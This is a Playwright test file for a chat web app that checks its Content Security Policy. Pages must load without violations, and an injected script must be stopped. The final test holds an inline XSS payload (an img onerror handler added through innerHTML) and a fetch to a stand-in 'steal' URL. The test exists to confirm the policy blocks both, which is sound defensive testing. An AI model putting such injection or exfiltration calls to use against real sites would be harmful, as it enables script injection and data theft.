import { test, expect, type Page } from "@playwright/test";
import { bubble, createUser, openChat, sendMessage, signIn } from "./support";

/*
 * The Content Security Policy is enforced and the app works under it (S17).
 * Any violation shows up in the page, whichever directive it breaks.
 */
async function recordViolations(page: Page): Promise<string[]> {
  const seen: string[] = [];
  await page.exposeFunction("reportCspViolation", (violation: string) => seen.push(violation));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (e) => {
      const report = (window as unknown as { reportCspViolation: (v: string) => void }).reportCspViolation;
      report(`${e.effectiveDirective} blocked ${e.blockedURI} on ${location.pathname}`);
    });
  });
  return seen;
}

test("signed-out pages load with an enforced policy and no violations", { tag: "@smoke" }, async ({ page }) => {
  const violations = await recordViolations(page);
  const paths = [
    "/login",
    "/signup",
    "/forgot-password",
    "/reset-password",
    "/verify-email",
    "/nothing-here",
  ];
  for (const path of paths) {
    const response = await page.goto(path, { waitUntil: "networkidle" });
    const policy = response!.headers()["content-security-policy"];
    expect(policy, path).toMatch(/script-src 'self' 'nonce-[^']+' 'strict-dynamic'/);
    expect(policy, path).toContain("frame-ancestors 'none'");
  }
  expect(violations).toEqual([]);
});

test("a conversation, photos and settings cause no violations", async ({ browser, request, baseURL }) => {
  const [ada, grace] = await Promise.all([createUser(request, "Ada Policy"), createUser(request, "Grace Policy")]);
  const { context, page, api } = await signIn(browser, ada);
  await api.directChat(grace, baseURL!);
  const violations = await recordViolations(page);

  await page.goto("/chats");
  await openChat(page, "Grace Policy");
  await expect(page.getByText("No messages with Grace Policy yet")).toBeVisible();
  await sendMessage(page, "Sent over the socket");
  await expect(bubble(page, "Sent over the socket")).toBeVisible();

  // A photo: a blob: preview first, then the uploaded one
  await page.locator('input[type="file"]').first().setInputFiles({
    name: "dot.png",
    mimeType: "image/png",
    buffer: Buffer.from(
      "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
      "base64",
    ),
  });
  await expect(page.getByRole("button", { name: /Open image from/ })).toBeVisible();

  await page.goto("/settings", { waitUntil: "networkidle" });
  await page.goto("/auth/success", { waitUntil: "networkidle" });
  expect(violations).toEqual([]);
  await context.close();
});

test("an injected script doesn't run, and can't send anything out", async ({ page }) => {
  const violations = await recordViolations(page);
  await page.goto("/login");
  const result = await page.evaluate(async () => {
    // How an injected tag usually arrives: as markup
    const holder = document.createElement("div");
    holder.innerHTML = `<img src="/missing.png" onerror="window.pwned = true">`;
    document.body.append(holder);
    const sent = await fetch("https://example.com/steal").then(
      () => true,
      () => false,
    );
    return { sent, pwned: "pwned" in window };
  });
  expect(result).toEqual({ sent: false, pwned: false });
  await expect.poll(() => violations.join("\n")).toMatch(/script-src-attr/);
  expect(violations.join("\n")).toMatch(/connect-src blocked https:\/\/example\.com/);
});
